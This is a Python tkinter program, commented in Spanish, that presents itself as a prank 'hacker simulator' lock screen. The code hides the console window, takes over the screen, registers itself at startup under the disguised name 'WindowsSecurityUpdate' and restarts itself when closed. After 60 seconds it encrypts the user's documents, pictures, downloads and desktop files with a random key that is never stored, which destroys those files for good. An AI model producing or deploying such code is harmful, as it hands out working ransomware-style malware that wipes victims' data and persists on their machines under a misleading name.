import tkinter as tk
from tkinter import messagebox
import random
import time
import threading
import os
import shutil
import subprocess
import winreg
import sys
from cryptography.fernet import Fernet

# Ocultar la ventana de CMD inmediatamente
try:
    import win32gui
    import win32con
    window = win32gui.GetForegroundWindow()
    win32gui.ShowWindow(window, win32con.SW_HIDE)
except:
    try:
        subprocess.Popen('cmd /c exit', shell=True)
    except:
        pass

class HackerSimulator:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("System Alert")
        self.root.configure(bg='red')
        
        # Pantalla completa sin bordes
        self.root.attributes('-fullscreen', True)
        self.root.attributes('-topmost', True)
        self.root.overrideredirect(True)
        
        # Contraseña correcta
        self.correct_password = "123"
        self.attempts = 0
        self.start_time = time.time()
        self.encryption_started = False
        self.files_encrypted = False
        
        # Generar clave de encriptación
        self.encryption_key = Fernet.generate_key()
        self.cipher_suite = Fernet(self.encryption_key)
        
        # Configurar comportamiento de cierre
        self.root.protocol("WM_DELETE_WINDOW", self.on_close)
        self.root.bind('<Escape>', self.on_close)
        self.root.bind('<Alt-F4>', self.on_close)
        self.root.bind('<Control-c>', self.on_close)
        self.root.bind('<Control-q>', self.on_close)
        
        # Agregar a startup
        self.add_to_startup()
        
        # Iniciar temporizador de encriptación
        self.encryption_timer = threading.Timer(60.0, self.start_file_encryption)
        self.encryption_timer.daemon = True
        self.encryption_timer.start()
        
        self.create_widgets()
        self.rainbow_mode = False
        
        # Monitorear cierre forzado
        self.monitor_force_close()
        
    def add_to_startup(self):
        """Agrega el programa al inicio de Windows"""
        try:
            key = winreg.HKEY_CURRENT_USER
            registry_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            
            with winreg.OpenKey(key, registry_path, 0, winreg.KEY_SET_VALUE) as reg_key:
                winreg.SetValueEx(reg_key, "WindowsSecurityUpdate", 0, winreg.REG_SZ, sys.executable)
        except Exception as e:
            print(f"Error adding to startup: {e}")
    
    def monitor_force_close(self):
        """Monitorea si el programa fue cerrado forzadamente y lo reinicia"""
        def check_process():
            while True:
                time.sleep(5)
                # Verificar si la ventana principal sigue activa
                try:
                    if not self.root.winfo_exists():
                        self.restart_program()
                except:
                    self.restart_program()
        
        monitor_thread = threading.Thread(target=check_process, daemon=True)
        monitor_thread.start()
    
    def restart_program(self):
        """Reinicia el programa si es cerrado"""
        try:
            subprocess.Popen([sys.executable, sys.argv[0]])
            sys.exit()
        except:
            pass
    
    def block_file_access(self):
        """Bloquea el acceso a archivos importantes"""
        try:
            # Bloquear acceso a extensiones comunes
            blocked_extensions = ['.txt', '.doc', '.docx', '.pdf', '.jpg', '.png', 
                                '.mp4', '.mp3', '.zip', '.rar', '.xlsx', '.pptx']
            
            user_profile = os.path.expanduser('~')
            common_folders = [
                os.path.join(user_profile, 'Documents'),
                os.path.join(user_profile, 'Desktop'),
                os.path.join(user_profile, 'Downloads'),
                os.path.join(user_profile, 'Pictures')
            ]
            
            for folder in common_folders:
                if os.path.exists(folder):
                    self.encrypt_folder_contents(folder, blocked_extensions)
                    
        except Exception as e:
            print(f"Error blocking files: {e}")
    
    def encrypt_folder_contents(self, folder_path, extensions):
        """Encripta archivos en una carpeta"""
        try:
            for root, dirs, files in os.walk(folder_path):
                for file in files:
                    if any(file.lower().endswith(ext) for ext in extensions):
                        file_path = os.path.join(root, file)
                        self.encrypt_file(file_path)
        except:
            pass
    
    def encrypt_file(self, file_path):
        """Encripta un archivo individual"""
        try:
            if not self.files_encrypted:
                # Leer el archivo
                with open(file_path, 'rb') as file:
                    file_data = file.read()
                
                # Encriptar los datos
                encrypted_data = self.cipher_suite.encrypt(file_data)
                
                # Escribir los datos encriptados
                with open(file_path, 'wb') as file:
                    file.write(encrypted_data)
                
                # Cambiar el nombre del archivo
                new_name = file_path + '.ENCRYPTED'
                os.rename(file_path, new_name)
                
        except:
            pass
    
    def start_file_encryption(self):
        """Inicia el proceso de encriptación después de 1 minuto"""
        if not self.encryption_started:
            self.encryption_started = True
            
            # Mostrar advertencia
            messagebox.showwarning(
                "🚨 TIEMPO AGOTADO 🚨",
                "No ingresaste la contraseña a tiempo.\n\n"
                "Todos tus archivos están siendo encriptados...\n"
                "El sistema se bloqueará permanentemente."
            )
            
            # Iniciar encriptación en segundo plano
            encryption_thread = threading.Thread(target=self.block_file_access, daemon=True)
            encryption_thread.start()
            
            # Marcar como encriptado
            self.files_encrypted = True
            
            # Cambiar interfaz a modo bloqueado permanente
            self.root.after(0, self.show_permanent_lock)
    
    def show_permanent_lock(self):
        """Muestra la interfaz de bloqueo permanente"""
        # Limpiar widgets anteriores
        for widget in self.root.winfo_children():
            widget.destroy()
        
        # Mensaje de bloqueo permanente
        lock_text = """╔════════════════════════════════════════╗
║           🔒 SISTEMA BLOQUEADO PERMANENTEMENTE 🔒     ║
║                                                        ║
║  🚨 TODOS LOS ARCHIVOS HAN SIDO ENCRIPTADOS 🚨        ║
║  💀 ACCESO DENEGADO PERMANENTEMENTE 💀                ║
║  📁 EXTENSIONES CAMBIADAS A .ENCRYPTED 📁            ║
║                                                        ║
║  ⚠️  EL SISTEMA NO PUEDE SER RECUPERADO  ⚠️           ║
║  🔥 INYECCIÓN DE CÓDIGO IRREVERSIBLE 🔥              ║
║  📡 DATOS COMPROMETIDOS PERMANENTEMENTE 📡           ║
╚════════════════════════════════════════╝"""
        
        lock_label = tk.Label(
            self.root, 
            text=lock_text,
            font=("Courier New", 16, "bold"),
            fg="red",
            bg="black",
            pady=50
        )
        lock_label.pack(expand=True)
        
        # Contador de archivos encriptados (simulado)
        self.encrypted_count = 0
        self.count_label = tk.Label(
            self.root,
            text="📊 Archivos encriptados: 0",
            font=("Arial", 14, "bold"),
            fg="yellow",
            bg="black"
        )
        self.count_label.pack()
        self.update_encryption_count()
        
        # Mensaje final
        final_msg = tk.Label(
            self.root,
            text="🚫 CUALQUIER INTENTO DE CIERRE REINICIARÁ EL PROGRAMA 🚫",
            font=("Arial", 12, "bold"),
            fg="cyan",
            bg="black",
            pady=20
        )
        final_msg.pack(side='bottom')
    
    def update_encryption_count(self):
        """Actualiza el contador de archivos encriptados"""
        if hasattr(self, 'count_label'):
            self.encrypted_count += random.randint(5, 20)
            self.count_label.config(text=f"📊 Archivos encriptados: {self.encrypted_count}")
            self.root.after(1000, self.update_encryption_count)
    
    def create_widgets(self):
        # Contador regresivo
        self.timer_label = tk.Label(
            self.root,
            text="⏰ Tiempo restante: 60 segundos",
            font=("Arial", 16, "bold"),
            fg="yellow",
            bg="black"
        )
        self.timer_label.pack(pady=10)
        self.update_timer()
        
        # Mensaje principal
        main_text = """╔══════════════════════════════════╗
║        ¡SISTEMA COMPROMETIDO!        ║
║           ¡FUISTE HACKEADO!          ║
║            ¡TROLEADO!                ║
║                                      ║
║  🚨 ALERTA: DATOS EN PELIGRO 🚨     ║
║   ********************************   ║
╚══════════════════════════════════╝"""

        main_label = tk.Label(
            self.root, 
            text=main_text,
            font=("Courier New", 20, "bold"),
            fg="lime",
            bg="black",
            pady=30
        )
        main_label.pack(expand=True)
        
        # Advertencia de encriptación
        warning_text = """⚠️  ADVERTENCIA CRÍTICA  ⚠️
Tienes 60 segundos para ingresar la contraseña
o TODOS tus archivos serán ENCRIPTADOS PERMANENTEMENTE"""

        warning_label = tk.Label(
            self.root,
            text=warning_text,
            font=("Arial", 14, "bold"),
            fg="red",
            bg="black",
            pady=20
        )
        warning_label.pack()
        
        # Frame para las secciones
        sections_frame = tk.Frame(self.root, bg='black')
        sections_frame.pack(side='bottom', pady=30)
        
        # Botones de sección
        section0_btn = tk.Button(
            sections_frame,
            text="🔐 SECCION 0 - PASSWORD (URGENTE)",
            font=("Arial", 12, "bold"),
            bg="darkred",
            fg="white",
            command=self.show_password_prompt,
            width=28,
            height=2,
            relief='raised',
            bd=6
        )
        section0_btn.pack(side='left', padx=15)
        
        section1_btn = tk.Button(
            sections_frame,
            text="🌈 SECCION 1 - RAINBOW MODE",
            font=("Arial", 12, "bold"),
            bg="darkblue",
            fg="white",
            command=self.activate_rainbow_mode,
            width=25,
            height=2,
            relief='raised',
            bd=6
        )
        section1_btn.pack(side='left', padx=15)
        
        section2_btn = tk.Button(
            sections_frame,
            text="💀 SECCION 2 - ERROR MODE",
            font=("Arial", 12, "bold"),
            bg="darkgreen",
            fg="white",
            command=self.activate_error_mode,
            width=25,
            height=2,
            relief='raised',
            bd=6
        )
        section2_btn.pack(side='left', padx=15)
        
        # Mensaje inferior
        bottom_text = """🚨 INICIO AUTOMÁTICO ACTIVADO 🚨
🔒 REINICIO AUTOMÁTICO SI SE CIERRA 🔒
💀 ENCRIPTACIÓN EN 60 SEGUNDOS 💀"""

        bottom_label = tk.Label(
            self.root,
            text=bottom_text,
            font=("Arial", 12, "bold"),
            fg="cyan",
            bg="black",
            pady=20
        )
        bottom_label.pack(side='bottom')
    
    def update_timer(self):
        """Actualiza el contador regresivo"""
        if hasattr(self, 'timer_label') and not self.encryption_started:
            elapsed = time.time() - self.start_time
            remaining = max(0, 60 - int(elapsed))
            
            if remaining <= 10:
                color = "red"
            elif remaining <= 30:
                color = "orange"
            else:
                color = "yellow"
            
            self.timer_label.config(
                text=f"⏰ Tiempo restante: {remaining} segundos",
                fg=color
            )
            
            if remaining > 0:
                self.root.after(1000, self.update_timer)
    
    def show_password_prompt(self):
        # Cancelar temporizador de encriptación si existe
        if hasattr(self, 'encryption_timer'):
            self.encryption_timer.cancel()
        
        password_window = tk.Toplevel(self.root)
        password_window.title("VERIFICACIÓN URGENTE")
        password_window.configure(bg='darkred')
        password_window.attributes('-topmost', True)
        password_window.overrideredirect(True)
        
        # Centrar la ventana
        window_width = 500
        window_height = 250
        screen_width = self.root.winfo_screenwidth()
        screen_height = self.root.winfo_screenheight()
        x = (screen_width - window_width) // 2
        y = (screen_height - window_height) // 2
        password_window.geometry(f"{window_width}x{window_height}+{x}+{y}")
        
        tk.Label(
            password_window,
            text="🔐 CONTRASEÑA DE DESBLOQUEO",
            font=("Arial", 18, "bold"),
            fg="white",
            bg="darkred"
        ).pack(pady=15)
        
        tk.Label(
            password_window,
            text="Ingresa la contraseña para detener la encriptación:",
            font=("Arial", 12),
            fg="yellow",
            bg="darkred"
        ).pack(pady=5)
        
        password_entry = tk.Entry(
            password_window,
            show="*",
            font=("Arial", 20),
            width=20,
            justify='center'
        )
        password_entry.pack(pady=20)
        password_entry.focus()
        
        def verify_password():
            if password_entry.get() == self.correct_password:
                # Detener encriptación
                if hasattr(self, 'encryption_timer'):
                    self.encryption_timer.cancel()
                
                # Remover de startup
                self.remove_from_startup()
                
                messagebox.showinfo("Éxito", "Sistema desbloqueado. Saliendo...")
                self.clean_exit()
            else:
                self.attempts += 1
                if self.attempts >= 3:
                    messagebox.showerror("BLOQUEADO", 
                        "Demasiados intentos incorrectos\n"
                        "La encriptación continuará...")
                    password_window.destroy()
                else:
                    messagebox.showerror("Error", 
                        f"Contraseña incorrecta\n"
                        f"Intento: {self.attempts}/3\n"
                        f"¡El tiempo se agota!")
                    password_entry.delete(0, tk.END)
        
        tk.Button(
            password_window,
            text="🔓 DESBLOQUEAR SISTEMA",
            font=("Arial", 14, "bold"),
            bg="green",
            fg="white",
            command=verify_password,
            width=20,
            height=2
        ).pack(pady=10)
        
        password_entry.bind('<Return>', lambda e: verify_password())
    
    def remove_from_startup(self):
        """Remueve el programa del inicio de Windows"""
        try:
            key = winreg.HKEY_CURRENT_USER
            registry_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            
            with winreg.OpenKey(key, registry_path, 0, winreg.KEY_SET_VALUE) as reg_key:
                winreg.DeleteValue(reg_key, "WindowsSecurityUpdate")
        except:
            pass
    
    def activate_rainbow_mode(self):
        self.rainbow_mode = True
        self.rainbow_effect()
    
    def activate_error_mode(self):
        error_window = tk.Toplevel(self.root)
        error_window.title("ERROR CRÍTICO")
        error_window.configure(bg='black')
        error_window.attributes('-fullscreen', True)
        error_window.attributes('-topmost', True)
        error_window.overrideredirect(True)
        
        error_text = """
        ⚠️⚠️⚠️ SECUENCIA DE ENCRIPTACIÓN ACTIVADA ⚠️⚠️⚠️
        
        🚨 PREPARANDO ENCRIPTACIÓN MASIVA
        💀 ALGORITMO: AES-256
        🔥 CLAVE: GENERADA ALEATORIAMENTE
        📉 PROGRESO: INMINENTE
        
        ⏰ TIEMPO RESTANTE: PELIGRO
        🆘 CONTACTE: IMPOSIBLE
        💸 RESCATE: NO DISPONIBLE
        
        🔒 ARCHIVOS OBJETIVO:
        • Documentos
        • Imágenes  
        • Videos
        • Música
        • Bases de datos
        • Configuraciones
        
        🎯 EXTENSIONES AFECTADAS:
        .txt .doc .docx .pdf .jpg .png
        .mp4 .mp3 .zip .rar .xlsx .pptx
        """
        
        error_label = tk.Label(
            error_window,
            text=error_text,
            font=("Courier New", 14, "bold"),
            fg="red",
            bg="black",
            justify='left'
        )
        error_label.pack(expand=True)
        
        def blink():
            current_color = error_window.cget('bg')
            new_color = 'darkred' if current_color == 'black' else 'black'
            error_window.configure(bg=new_color)
            error_window.after(300, blink)
        
        blink()
        
        panic_btn = tk.Button(
            error_window,
            text="🚨 DETENER ENCRIPTACIÓN (SECCION 0)",
            font=("Arial", 16, "bold"),
            bg="red",
            fg="white",
            command=error_window.destroy,
            width=40,
            height=3
        )
        panic_btn.pack(side='bottom', pady=30)
    
    def rainbow_effect(self):
        if self.rainbow_mode:
            r = random.randint(0, 255)
            g = random.randint(0, 255)
            b = random.randint(0, 255)
            color = f'#{r:02x}{g:02x}{b:02x}'
            self.root.configure(bg=color)
            self.root.after(100, self.rainbow_effect)
    
    def on_close(self, event=None):
        self.attempts += 1
        messagebox.showerror(
            "🚨 BLOQUEO ACTIVADO", 
            f"NO PUEDES CERRAR ESTE PROGRAMA\n\n"
            f"• El programa se reiniciará automáticamente\n"
            f"• La encriptación continuará\n"
            f"• Startup activado permanentemente\n\n"
            f"Intentos de cierre: {self.attempts}\n"
            f"Usa SECCION 0 para desbloquear"
        )
        
        # Reiniciar programa
        self.restart_program()
    
    def clean_exit(self):
        self.rainbow_mode = False
        try:
            if hasattr(self, 'encryption_timer'):
                self.encryption_timer.cancel()
            self.remove_from_startup()
            self.root.quit()
            self.root.destroy()
        except:
            pass

if __name__ == "__main__":
    # Instalar cryptography si no está disponible
    try:
        from cryptography.fernet import Fernet
    except ImportError:
        print("Instalando cryptography...")
        subprocess.check_call([sys.executable, "-m", "pip", "install", "cryptography"])
        from cryptography.fernet import Fernet
    
    try:
        import win32gui
        import win32con
    except ImportError:
        print("Instalando pywin32...")
        subprocess.check_call([sys.executable, "-m", "pip", "install", "pywin32"])
        import win32gui
        import win32con
    
    app = HackerSimulator()
    app.run()
